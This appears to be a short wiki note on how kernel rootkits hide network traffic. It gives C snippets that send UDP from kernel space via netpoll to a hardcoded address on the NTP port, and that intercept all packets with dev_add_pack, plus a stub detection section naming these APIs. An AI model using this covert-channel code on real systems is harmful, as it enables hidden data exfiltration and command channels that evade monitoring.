## Hidden network traffic 

TODO

### Example    

netpoll_send_udp:     

```
void np_init(void)
{
    nps.name = '\x00';
    strlcpy(nps.dev_name, "eth0", IFNAMSIZ);
    nps.local_ip.ip         = htonl((unsigned long)0x0A000005);
    nps.local_ip.in.s_addr  = htonl((unsigned long)0x0A000005);
    nps.remote_ip.ip        = htonl((unsigned long)0x0A00000A);
    nps.remote_ip.in.s_addr = htonl((unsigned long)0x0A00000A);
    nps.local_port          = 42420;
    nps.remote_port         = 123;
    nps.ipv6                = 0;
    memset(nps.remote_mac, 0xff, ETH_ALEN);
    netpoll_setup(&nps);
    np = &nps;
}

void send_udp(const char *buf)
{
    int len;

    len = strlen(buf);
    netpoll_send_udp(np, buf, len);
}
```

dev_add_pack:    

```

int packet_func(struct sk_buff *skb, struct net_device *dev, 
                      struct packet_type *pt, struct net_device *deev) 
{
    if (skb->pkt_type == PACKET_HOST)
    {
        process_packet(skb); 
        kfree_skb(skb);
    }
    return 0;
}

int init_module(void)
{
    // [...]
    net_if_proto.dev =  NULL;
    net_if_proto.type = htons(ETH_P_ALL); 
    net_if_proto.func = packet_func;
    dev_add_pack(&net_if_proto);
    // [...]
}
```

### Detection     

TODO - unusual APIs (dev_add_pack used sometimes e.g adding bridge, netpoll_send_udp low-level network console, dump, and debugger code)     

